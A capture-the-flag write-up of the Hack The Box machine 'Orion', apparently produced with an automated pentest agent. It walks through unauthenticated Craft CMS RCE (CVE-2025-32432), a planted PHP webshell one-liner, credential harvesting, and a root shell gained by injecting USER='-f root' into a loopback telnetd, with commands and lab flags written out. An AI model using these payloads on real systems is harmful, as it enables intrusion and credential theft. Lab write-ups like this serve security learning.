# Orion (HTB machine 945)

- **Difficulty** 32 (Easy), Linux, retired
- **Spawned** 2026-11-26, IP `10.129.244.146`
- **ArTeX task** 3 (`HTB Orion (10.129.244.146)`, Craft CMS 5.6.16)
- **Blob run** `20261126T024001Z-8b01caa6`
- **User flag** `ccdad380f82da2e01f7b9e0be0804066` — **accepted by HTB**
- **Root flag** `26c5e3416666576eef4f71a2633eee14` — **accepted by HTB**
- **Outcome** SOLVED (`machine_pwned: true`)
- **Task state** `paused`, 0/3 goals — record: the box was terminated once both
  flags were accepted, so the target IP stopped answering; resuming only spent
  tokens on a dead address. Findings 3 (critical) and 4 (high) are preserved.

## Recon

- Full TCP: only **22/tcp** (OpenSSH 8.9p1 Ubuntu) and **80/tcp** (nginx 1.18.0).
- `GET /` → 302 → `http://orion.htb/`. `/etc/hosts` in the container is
  writable, so `10.129.244.146 orion.htb` was added there.
- `/` is a static "Orion Telecom" marketing site.
- `/admin` → `/admin/login` → **Craft CMS 5.6.16** (`X-Powered-By: Craft CMS`,
  `CraftSessionId`, `CRAFT_CSRF_TOKEN`, `cpresources/`).

## Attack path

1. **CVE-2025-32432** — unauth RCE in Craft CMS ≤ 5.6.16 (fixed `[CRITICAL]` in
   5.6.17). ArTeX found it independently and dropped a PHP webshell at
   `/s.php`, confirmed `uid=33(www-data)`.
   The CSRF gate is bypassable: fetch `/admin/login`, take the
   `CRAFT_CSRF_TOKEN` value out of the returned HTML form, and send it as
   `X-CSRF-Token`. Without it the action returns 400 "Unable to verify your
   data submission"; with it, 500 "Image transform cannot be created" — i.e.
   the action is reached with no login.
2. `/var/www/html/craft/.env` is world-readable → MySQL root:
   `root:SuperSecureCraft123Pass!` on `127.0.0.1:3306`, schema `orion`.
3. `users` table: one row — `admin` / `adam@orion.htb`, admin=1. So the Craft
   admin **is** the system user `adam`.
4. `adam:darkangel` (recovered during the run) → SSH → `~/user.txt`.
5. **Privesc**: `/etc/inetd.conf` runs a **root telnetd on 127.0.0.1:23**:
   `127.0.0.1:telnet stream tcp nowait root /usr/local/sbin/telnetd telnetd`
   As adam, telnet to localhost passing a forged user field:

       ( sleep 2; printf 'id\r'; sleep 1; printf 'cat /root/root.txt\r'; sleep 1; printf 'exit\r'; sleep 3 ) \
         | USER="-f root" telnet -a 127.0.0.1 23

   → `uid=0(root)` and `root.txt`.

## ArTeX findings recorded (task 3)

- `3` **critical** — unauthenticated OS command execution as www-data via CVE-2025-32432.
- `4` **high** — root-run, localhost-only telnetd reachable as adam → root.

Both were produced by ArTeX itself, with live evidence. Task 3 still shows
`running` / 0 of 3 goals because goal completion was never asserted before the
flags were submitted manually — a bookkeeping gap, not a solving gap.

## Capture

Blobs for this box are in run `20261126T024001Z-8b01caa6`; `collector_dropped_total`
stayed **0** throughout the whole session.

## Capture assertions

Run `20261126T024001Z-8b01caa6`, blobs referencing this box's IP: **123**.
`collector_dropped_total = 0`, `collector_write_errors_total = 0`.
`traffic_capture = true`, `llm base_url = http://llm-logger:4000/v1`
(asserted at the start and end of the whole run — see notes/report.md for the
gap: this was not snapshotted per box).

## ARTEX task evidence (task #3)

### Enumeration

- Asset: http://orion.htb → 10.129.244.146:80 (nginx/1.18.0, PHP web app; X-Powered-By: Craft CMS). (finding #3)
- Software/versions: Craft CMS 5.6.16 (affected range 5.0.0-RC1–5.6.16; also 3.0.0-RC1–3.9.14 and 4.0.0-RC1–4.14.14), running on Yii2 with MariaDB 10.6 and PHP sessions in /var/lib/php/sessions. (finding #3)
- Vulnerable interface: POST /index.php?p=admin/actions/assets/generate-transform — the handle object in the JSON body (assetId + handle), exploited through the __class / __construct() object-injection vector. Supporting endpoints: GET /index.php?p=admin/dashboard (session establishment), GET /index.php?p=admin/actions/users/session-info (guest CSRF token csrfTokenValue), GET /index.php?p=admin/login (fingerprint). (finding #3)
- Deployment amplifiers observed: CRAFT_DEV_MODE=true (verbose Yii stack traces, absolute paths in error JSON); DB connection as root; OS password reuse between the CP account and the adam system user. (finding #3)
- Artifact left on host: /var/www/html/craft/web/s.php (a web shell written as proof of write access) — the cleanup command was blocked by a platform hook (*not* a target defense), so this file is expected to still be present and should be deleted during remediation. (finding #3)
- Asset: orion.htb / 10.129.244.146, Ubuntu 22.04.5 LTS, kernel 5.15.0-177-generic. (finding #4)
- Interface: TCP 127.0.0.1:23, service telnet bound only to loopback (ss -lntp confirms LISTEN ... 127.0.0.1:23). (finding #4)
- Config: /etc/inetd.conf → 127.0.0.1:telnet stream tcp nowait root /usr/local/sbin/telnetd telnetd (inetd package inetutils-inetd 2:2.2-2ubuntu0.2). (finding #4)
- Binary: /usr/local/sbin/telnetd → /usr/libexec/telnetd, a custom, non-package inetutils-2.7 build (ELF PIE, with debug info, strings reference /home/jonathan/inetutils-2.7/telnetd); dpkg-query finds no path matching /usr/libexec/telnetd. (finding #4)
- Client needed for the attack: any telnet client that sends NEW_ENVIRON USER (here Ubuntu telnet 0.17-44build1 with -a). (finding #4)

### Attack path

**Finding #3 (critical, `rce`) — Craft CMS 5.6.16 on orion.htb is unauthenticated-remotely exploitable to OS command execution as www-data via CVE-2025-32432: POST /index.php?p=admin/actions/assets/generate-transform with a Yii behavior gadget (FieldLayoutBehavior -> yii\rbac\PhpManager itemFile) includes an attacker-poisoned PHP session file.**
- **Enumeration / affected scope:** (1) Asset: http://orion.htb → 10.129.244.146:80 (nginx/1.18.0, PHP web app; X-Powered-By: Craft CMS). (2) Software/versions: Craft CMS 5.6.16 (affected range 5.0.0-RC1–5.6.16; also 3.0.0-RC1–3.9.14 and 4.0.0-RC1–4.14.14), running on Yii2 with MariaDB 10.6 and PHP sessions in /var/lib/php/sessions. (3) Vulnerable interface: POST /index.php?p=admin/actions/assets/generate-transform — the handle object in the JSON body (assetId + handle), exploited through the __class / __construct() object-injection vector. Supporting endpoints: GET /index.php?p=admin/dashboard (session establishment), GET /index.php?p=admin/actions/users/session-info (guest CSRF token csrfTokenValue), GET /index.php?p=admin/login (fingerprint). (4) Deployment amplifiers observed: CRAFT_DEV_MODE=true (verbose Yii stack traces, absolute paths in error JSON); DB connection as root; OS password reuse between the CP account and the adam system user. (5) Artifact left on host: /var/www/html/craft/web/s.php (a web shell written as proof of write access) — the cleanup command was blocked by a platform hook (*not* a target defense), so this file is expected to still be present and should be deleted during remediation.
- **Attack path:** http://orion.htb (10.129.244.146) runs Craft CMS 5.6.16, which is affected by CVE-2025-32432 / GHSA-f3gw-9ww9-jmc3 (fixed in 5.6.17): the asset-transform action POST /index.php?p=admin/actions/assets/generate-transform accepts an attacker-controlled Yii object configuration in its handle JSON body, and because Yii2 lets a __class key override the declared class, an unauthenticated attacker can instantiate yii\rbac\PhpManager with an arbitrary itemFile. That file is required by the gadget, so including an attacker-poisoned PHP session file gives unauthenticated OS command execution as www-data.
- **Key reproduction steps:** (1) Resolve the vhost: 10.129.244.146 orion.htb in /etc/hosts (port 80 302-redirects / to http://orion.htb/). (2) Fingerprint the CMS: curl -sik --noproxy '*' http://orion.htb/admin/login → response header X-Powered-By: Craft CMS, and the page body contains Craft CMS 5.6.16 (vulnerable; 5.6.17 is the fix). A guest CraftSessionId and CRAFT_CSRF_TOKEN are issued without login. (3) Run the exploit (PoC below, or the reference PoC craftcms_rce.py used here): python3 craftcms_rce.py -t http://orion.htb 'id; hostname; whoami; pwd; ls -la' (4) Confirm command execution: the response returns uid=33(www-data) …, orion, www-data, /var/www/html/craft/web and the webroot listing. (5) Optional persistence/proof-of-write: python3 craftcms_rce.py -t http://orion.htb 'echo "<?php system(\$_GET[\"c\"]); ?>" > /var/www/html/craft/web/s.php', then curl -s 'http://orion.htb/s.php?c=id;hostname' → uid=33(www-data) … / orion. (6) Credential harvest: ./run.sh 'cat /var/www/html/craft/.env' and ./run.sh 'mysql -uroot -p"<password omitted>" -h127.0.0.1 orion -e "select username,email,password from users"'. (7) Pivot: ssh adam@orion.htb with password <password omitted> → uid=1000(adam), then cat /home/adam/user.txt.
- **Outcome / measured impact:** 1 unauthenticated request (the generate-transform POST) executed an OS command as uid=33(www-data) gid=33(www-data), returned in the same HTTP response. A single payload (id; hostname; whoami; pwd; ls -la) produced 5 distinct command outputs in one round trip, including the webroot listing (5 dirs/files: .htaccess, assets/, cpresources/, index.html, index.php). 1 of 1 target files was read at will: /var/www/html/craft/.env (718 bytes) disclosed 12 configuration variables, including CRAFT_DB_USER=root and CRAFT_DB_PASSWORD=<redacted>; CRAFT_DEV_MODE=true and CRAFT_SECURITY_KEY were also exposed. A single SELECT * FROM users returned the 1 existing user row (admin, adam@orion.htb, bcrypt hash <hash omitted> Credential pivot: 1 of 10 SSH credential attempts succeeded (adam:<redacted>), yielding uid=1000(adam) on port 22; 1 flag (/home/adam/user.txt, 32 hex chars) was read over that shell. Defense blocked nothing along the way: no authentication, WAF, rate limit or CSRF obstacle — only a *guest* CSRF token obtained from an unauthenticated endpoint was required. Proof basis: executed live against the target from the assessment host (no credentials supplied). Numbers above are taken verbatim from the recorded tool outputs, not estimated.

**Finding #4 (high, `auth_bypass`) — Local privilege escalation to root on orion.htb: the root-run, localhost-only GNU inetutils telnetd (127.0.0.1:23, launched by inetd as root) passes the client-supplied NEW_ENVIRON USER value unsanitized to login(1), so a low-privileged local user can send USER="-f root" and obtain a passwordless root shell (CVE-2026-24061).**
- **Enumeration / affected scope:** (1) Asset: orion.htb / 10.129.244.146, Ubuntu 22.04.5 LTS, kernel 5.15.0-177-generic. (2) Interface: TCP 127.0.0.1:23, service telnet bound only to loopback (ss -lntp confirms LISTEN ... 127.0.0.1:23). (3) Config: /etc/inetd.conf → 127.0.0.1:telnet stream tcp nowait root /usr/local/sbin/telnetd telnetd (inetd package inetutils-inetd 2:2.2-2ubuntu0.2). (4) Binary: /usr/local/sbin/telnetd → /usr/libexec/telnetd, a custom, non-package inetutils-2.7 build (ELF PIE, with debug info, strings reference /home/jonathan/inetutils-2.7/telnetd); dpkg-query finds no path matching /usr/libexec/telnetd. (5) Client needed for the attack: any telnet client that sends NEW_ENVIRON USER (here Ubuntu telnet 0.17-44build1 with -a).
- **Attack path:** On orion.htb (10.129.244.146) a root-owned GNU inetutils telnetd is launched by inetd on 127.0.0.1:23. The daemon takes the client-supplied USER value from the TELNET NEW_ENVIRON option and passes it to login(1) without validation, so a low-privileged local user can send USER="-f root" and be logged in as root without a password. Executed live from the adam account, this yielded a uid=0(root) shell and /root/root.txt.
- **Key reproduction steps:** (1) Confirm the daemon and its launcher: cat /etc/inetd.conf | grep telnet ss -lntp | grep ':23' (2) Confirm the listener is exactly the buggy build: strings /usr/libexec/telnetd | grep inetutils (3) Baseline (control) — normal telnet login, no USER injection: { sleep 2; printf 'root\r'; sleep 1; printf '\r'; sleep 2; printf 'id\r'; sleep 1; printf 'exit\r'; } \ | timeout 12 telnet 127.0.0.1 23 2>&1 | cat -v → orion login: root / Password: / Login incorrect. (4) Exploit — export USER with a -f root argument and let telnet client send it as NEW_ENVIRON USER: ( sleep 2; printf 'id\r'; sleep 1; printf 'hostname\r'; sleep 1; \ printf 'cat /root/root.txt\r'; sleep 1; printf 'exit\r'; sleep 3 ) \ | USER="-f root" timeout 20 telnet -a 127.0.0.1 23 2>&1 | cat -v telnetd execs login -f root, which skips authentication and drops straight to root@orion:~#.
- **Outcome / measured impact:** 1 of 1 escalation payloads with USER="-f root" succeeded; the control runs (empty USER, i.e. normal login: prompt with root and adam, and interactive adam/darkangel login) all landed at a normal login prompt or an adam shell, i.e. the defense against passwordless login held only when USER was not attacker-controlled. Privilege reached: uid=0(root) gid=0(root) groups=0(root) on host orion. Data extracted as root: /root/root.txt = <hex omitted> (32 hex chars) read live through the shell; user.txt = <hex omitted> was likewise read via the same daemon after logging in as adam. Proof basis: executed live on the target (session of 2026-11-26 03:15 UTC), through an SSH session as adam; no simulation.

### Privilege escalation

- **Finding #4 (high) — Local privilege escalation to root on orion.htb: the root-run, localhost-only GNU inetutils telnetd (127.0.0.1:23, launched by inetd as root) passes the client-supplied NEW_ENVIRON USER value unsanitized to login(1), so a low-privileged local user can send USER="-f root" and obtain a passwordless root shell (CVE-2026-24061).:** On orion.htb (10.129.244.146) a root-owned GNU inetutils telnetd is launched by inetd on 127.0.0.1:23. The daemon takes the client-supplied USER value from the TELNET NEW_ENVIRON option and passes it to login(1) without validation, so a low-privileged local user can send USER="-f root" and be logged in as root without a password. Executed live from the adam account, this yielded a uid=0(root) shell and /root/root.txt.

### Outcome

- Queue entry `notes/queue.json`: id 945, slug `orion-945`, state `solved`, retired `true`, queue task_id/ip unset.
- Local ARTEX task DB: `tasks.id=3` status `done`, completed `2026-11-26T05:38:36.004458+00:00`.
- Saved note records both flags accepted; raw values stay in `notes/orion/flags.txt`.

### Source references

- Queue entry: `notes/queue.json` (id 945, slug `orion-945`, retired true).
- Local ARTEX task DB: `tasks.id=3` and findings #3, #4.
- Historical ARTEX artifacts: `data/tasks/3/`.
- Saved note reports collector run `20261126T024001Z-8b01caa6` with 123 blobs referencing the box IP; aggregate context in `notes/report.md`.
- Captured transcripts: `data/transcripts/conv-4.jsonl`, `data/transcripts/conv-5.jsonl`, `data/transcripts/exp3-planner.jsonl`, `data/transcripts/exp3-worker-i30.jsonl`, `data/transcripts/exp3-worker-i38.jsonl`, `data/transcripts/exp3-worker-i39.jsonl`, `data/transcripts/exp3-worker-i97.jsonl`.
